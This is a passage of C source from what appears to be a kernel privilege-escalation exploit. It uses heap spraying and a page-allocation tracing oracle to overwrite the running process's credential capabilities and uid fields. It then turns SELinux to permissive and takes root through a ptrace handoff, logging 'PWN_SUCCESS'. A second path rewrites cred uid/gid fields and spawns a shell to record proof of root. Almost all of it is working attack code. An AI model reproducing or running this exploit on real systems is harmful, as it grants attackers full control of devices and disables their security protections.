			int npages = 0, full_pages = 0, mapped = 0, p, q, kk, w;
			int cap_tries = 0, selinux_ok = 0, diag_stage = 0, cap_mode = 0;
			unsigned int orig_uid = (unsigned int)getuid();
			if (!g_cred) {
				fprintf(stderr, "[SAFE] no cred\n");
				fflush(stderr);
				sleep(300);
				return 1;
			}
			fprintf(stderr, "[SAFE] cred=%lx cap_target=%lx\n",
				g_cred, g_cred + KP_OFF_CRED_CAP_EFF);
			fflush(stderr);
			for (i = 0; i < made; i++) {
				unsigned long pg;
				if (!g_map_addr[i])
					continue;
				mapped++;
				pg = g_map_addr[i] & ~KP_BASE_MASK;
				for (q = 0; q < npages; q++)
					if (pages[q].page == pg)
						break;
				if (q == npages) {
					pages[npages].page = pg;
					pages[npages].idx = i;
					pages[npages].count = 0;
					npages++;
				}
				pages[q].count++;
			}
			for (p = 0; p < npages; p++)
				for (q = p + 1; q < npages; q++)
					if (pages[q].count > pages[p].count) {
						struct safe_page tmp = pages[p];
						pages[p] = pages[q];
						pages[q] = tmp;
					}
			for (p = 0; p < npages; p++)
				if (pages[p].count == KP_TCPV6_OBJECTS_PER_SLAB)
					full_pages++;
			fprintf(stderr,
				"[SAFE] candidate pages=%d full=%d mapped=%d\n",
				npages, full_pages, mapped);
			fflush(stderr);
			/* Enable mm_page_alloc for the UDS page oracle. */
			(void)tf_write(
				"/sys/kernel/tracing/events/kmem/rss_stat/trigger",
				"enable_event:kmem:mm_page_alloc");
			(void)tf_write("/sys/kernel/tracing/tracing_on", "1");
			oracle_discard();
			g_oracle_n = 0;
			/* Calibrate memstart_addr from a fresh spray. */
			for (t = 0; t < 12 && !g_memstart_valid; t++) {
				int csent;
				oracle_discard();
				csent = uds_send_all(g_pl);
				oracle_collect_for_spray();
				fprintf(stderr,
					"[O] calib=%d sent=%d oracle=%d\n",
					t, csent, g_oracle_n);
				fflush(stderr);
				if (g_oracle_n > 0)
					(void)derive_memstart();
				if (!g_memstart_valid)
					usleep(30000);
			}
			if (!g_memstart_valid) {
				fprintf(stderr, "[O] memstart calibration failed\n");
				fflush(stderr);
				sleep(300);
				return 1;
			}
			{
				int resprays = 0, oracle_hits = 0, closed_kk;
				int sent = 0;
				unsigned long Q;
				int gi;

				/* --- CAP write: only on a PFN-verified UDS page --- */
				for (;;) {
					int pg_i = -1;
					if (cap_tries >= 48 || resprays > 1000)
						break;
					for (p = 0; p < npages; p++) {
						int has = 0;
						if (!oracle_has(pages[p].page))
							continue;
						for (i = 0; i < made && !has; i++) {
							if (!g_map_addr[i] ||
							    (g_map_addr[i] & ~KP_BASE_MASK) !=
							    pages[p].page)
								continue;
							for (kk = 0; kk < NCH; kk++)
								if (ch[i][kk] >= 0) {
									has = 1;
									break;
								}
						}
						if (has) {
							pg_i = p;
							break;
						}
					}
					if (pg_i < 0) {
						resprays++;
						oracle_discard();
						sent = uds_send_all(g_pl);
						oracle_collect_for_spray();
						if ((resprays & 15) == 0) {
							fprintf(stderr,
								"[O] respray=%d oracle=%d sent=%d\n",
								resprays, g_oracle_n,
								sent);
							fflush(stderr);
						}
						usleep(20000);
						continue;
					}
					Q = pages[pg_i].page;
					g_B = Q;
					cap_mode = diag_stage == 1 ? 1 :
						   (diag_stage == 2 ? 2 : 0);
					if (cap_mode == 1)
						build_safe_rfree_write(g_cred +
								       KP_OFF_CRED_CAP_PRM);
					else if (cap_mode == 2)
						build_safe_wfree_write(g_cred +
								       KP_OFF_CRED_UID);
					else
						build_safe_rfree_write(g_cred +
								       KP_OFF_CRED_CAP_EFF);
					oracle_discard();
					sent = uds_send_all(g_pl);
					oracle_collect_for_spray();
					if (!oracle_has(Q)) {
						resprays++;
						continue;
					}
					oracle_hits++;
					gi = -1;
					for (i = 0; i < made && gi < 0; i++) {
						if (!g_map_addr[i] ||
						    (g_map_addr[i] & ~KP_BASE_MASK) != Q)
							continue;
						for (kk = 0; kk < NCH; kk++)
							if (ch[i][kk] >= 0) {
								gi = i;
								break;
							}
					}
					if (gi < 0)
						continue;
					closed_kk = 0;
					for (kk = 0; kk < NCH && closed_kk < 3 && !capv;
					     kk++) {
						int fd = ch[gi][kk];
						if (fd < 0)
							continue;
						ch[gi][kk] = -1;
						closed_kk++;
						if (cap_mode == 0)
							cap_tries++;
						close_via_thread(fd, 0);
						for (w = 0; w < 5; w++) {
							usleep(20000);
							if (read_self_capeff(&capv) == 0 &&
							    capv)
								break;
						}
					}
					fprintf(stderr,
						"[O] verified %lx oracle=%d sent=%d closed=%d cap=%llx\n",
						Q, g_oracle_n, sent, closed_kk,
						capv);
					fflush(stderr);
					if (capv)
						break;
					if (cap_mode == 1) {
						unsigned long long prmv = 0;
						diag_stage = 2;
						if (read_self_caprm(&prmv) == 0)
							fprintf(stderr, "[D] cap_prm=%llx\n", prmv);
						fflush(stderr);
						continue;
					}
					if (cap_mode == 2) {
						diag_stage = 3;
						fprintf(stderr,
							"[D] uid_after_wfree=%d orig=%u\n",
							getuid(), orig_uid);
						fflush(stderr);
						continue;
					}
					if (diag_stage == 0)
						diag_stage = 1;
				}
				fprintf(stderr,
					"[SAFE] cap_eff=%llx after %d attempts, verified=%d resprays=%d (uid=%d)\n",
					capv, cap_tries, oracle_hits, resprays, getuid());
				fflush(stderr);
				if (!capv) {
					fprintf(stderr,
						"[SAFE] cap write missed verified pages\n");
					fflush(stderr);
					sleep(300);
					return 1;
				}
				resprays = 0;

				/* --- SELinux write: only on a PFN-verified page --- */
				for (;;) {
					int pg_i = -1;
					int self_tries = 0;
					if (resprays > 240)
						break;
					for (p = 0; p < npages; p++) {
						int has = 0;
						if (!oracle_has(pages[p].page))
							continue;
						for (i = 0; i < made && !has; i++) {
							if (!g_map_addr[i] ||
							    (g_map_addr[i] & ~KP_BASE_MASK) !=
							    pages[p].page)
								continue;
							for (kk = 0; kk < NCH; kk++)
								if (ch[i][kk] >= 0) {
									has = 1;
									break;
								}
						}
						if (has) {
							pg_i = p;
							break;
						}
					}
					if (pg_i < 0) {
						resprays++;
						oracle_discard();
						sent = uds_send_all(g_pl);
						oracle_collect_for_spray();
						if (sent == 0) {
							fprintf(stderr,
								"[O] selinux respray sent=0 resprays=%d oracle=%d\n",
								resprays, g_oracle_n);
							fflush(stderr);
						}
						usleep(20000);
						continue;
					}
					Q = pages[pg_i].page;
					g_B = Q;
					build_safe_wfree_write(selinux);
					oracle_discard();
					sent = uds_send_all(g_pl);
					oracle_collect_for_spray();
					if (!oracle_has(Q)) {
						resprays++;
						continue;
					}
					gi = -1;
					for (i = 0; i < made && gi < 0; i++) {
						if (!g_map_addr[i] ||
						    (g_map_addr[i] & ~KP_BASE_MASK) != Q)
							continue;
						for (kk = 0; kk < NCH; kk++)
							if (ch[i][kk] >= 0) {
								gi = i;
								break;
							}
					}
					if (gi < 0)
						continue;
					for (kk = 0; kk < NCH && self_tries < 4 &&
					     !selinux_ok; kk++) {
						int fd = ch[gi][kk];
						if (fd < 0)
							continue;
						ch[gi][kk] = -1;
						self_tries++;
						close_via_thread(fd, 0);
						for (w = 0; w < 5; w++) {
							usleep(20000);
							if (read_selinux_enforce() == 0) {
								selinux_ok = 1;
								break;
							}
						}
					}
					fprintf(stderr,
						"[O] selinux verified=%lx oracle=%d sent=%d ok=%d\n",
						Q, g_oracle_n, sent, selinux_ok);
					fflush(stderr);
					if (selinux_ok)
						break;
				}
			}
			if (!selinux_ok) {
				fprintf(stderr,
					"[SAFE] selinux write did not land\n");
				fflush(stderr);
				sleep(300);
				return 1;
			}
			fprintf(stderr,
				"[SAFE] selinux permissive (uid=%d) cap_eff=%llx\n",
				getuid(), capv);
			fflush(stderr);
			fprintf(stderr, "[SAFE] ptrace handoff begin\n");
			fflush(stderr);
			if (root_via_ptrace() == 0) {
				fprintf(stderr, "PWN_SUCCESS\n");
				fflush(stderr);
				fsync(1);
				fsync(2);
				if (getenv("UAR466_EXIT_OK"))
					return 0;
				for (;;)
					sleep(3600);
			}
			fprintf(stderr, "[SAFE] ptrace handoff failed\n");
			fflush(stderr);
			sleep(300);
			return 1;
		}
		{
			uint32_t lo = 0;
			unsigned long prev;
			unsigned long task;
			if (rd32(&cur_data, init_t + KP_OFF_TASK_TASKS_PREV, &lo, 1) < 0) {
				fprintf(stderr, "[X] rd prev lo fail\n");
				return 1;
			}
			prev = KP_DIRECT_MAP_BASE | lo;
			fprintf(stderr, "[R0] prev=%lx\n", prev);
			task = prev - KP_OFF_TASK_TASKS;
			fprintf(stderr, "[R0] t=%lx\n", task);
			{
				uint32_t clo = 0;
				if (rd32_any(&cur_data, task + KP_OFF_TASK_CRED, &clo) < 0) {
					fprintf(stderr, "[X] cred lo fail\n");
					return 1;
				}
				if (clo == 0) {
					fprintf(stderr, "[X] cred lo zero\n");
					return 1;
				}
				cred = KP_DIRECT_MAP_BASE | clo;
				fprintf(stderr, "[T] cred=%lx\n", cred);
			}
		}
		if (!cred) {
			fprintf(stderr, "[X] no cred\n");
			return 1;
		}
		{
			pool_trigger(cred + KP_OFF_CRED_CAP_PRM, 1);
			pool_trigger(cred + KP_OFF_CRED_CAP_PRM + 4, 1);
			pool_trigger(cred + KP_OFF_CRED_CAP_EFF, 1);
			pool_trigger(cred + KP_OFF_CRED_CAP_EFF + 4, 1);
		}
		{
			uint32_t uv = 0;
			char *av[] = { "/bin/sh", "-c",
				"id > /tmp/rootproof; grep -E 'Uid|Gid|CapEff' /proc/self/status >> /tmp/rootproof",
				NULL };
			char *ev[] = { "PATH=/bin:/sbin", NULL };
			pid_t p;
			int f;
			char out[512];
			int m;
			fprintf(stderr, "[S1] pre-uid pi=%d uid=%d euid=%d\n", g_pi, getuid(), geteuid());
			if (rd32_any(&cur_data, cred + KP_OFF_CRED_UID, &uv) == 0)
				fprintf(stderr, "[C] cred uid=%u\n", uv);
			else
				uv = UAR466_UID_NOBODY;
			if (uv != 0) {
				pool_trigger(cred + KP_OFF_CRED_UID, uv);
				pool_trigger(cred + KP_OFF_CRED_EUID, uv);
				pool_trigger(cred + KP_OFF_CRED_FSUID, uv);
				pool_trigger(cred + KP_OFF_CRED_GID, uv);
				pool_trigger(cred + KP_OFF_CRED_EGID, uv);
				pool_trigger(cred + KP_OFF_CRED_FSGID, uv);
			}
			fprintf(stderr, "[S2] after uid wr uid=%d euid=%d gid=%d\n", getuid(), geteuid(), getgid());
			fprintf(stderr, "[W] used=%d uid=%d euid=%d gid=%d\n",
				g_pi, getuid(), geteuid(), getgid());
			p = fork();
			if (p == 0) {
				execve("/bin/sh", av, ev);
				_exit(1);
			}
			waitpid(p, NULL, 0);
			f = open("/tmp/rootproof", O_RDONLY);
			if (f >= 0) {
				m = (int)read(f, out, sizeof(out) - 1);
				if (m > 0) {
					out[m] = 0;
					fprintf(stderr, "[WIN] %s\n", out);
				}
				close(f);
			}
		}
	}
	fprintf(stderr, "[X] done\n");
	return 0;
}
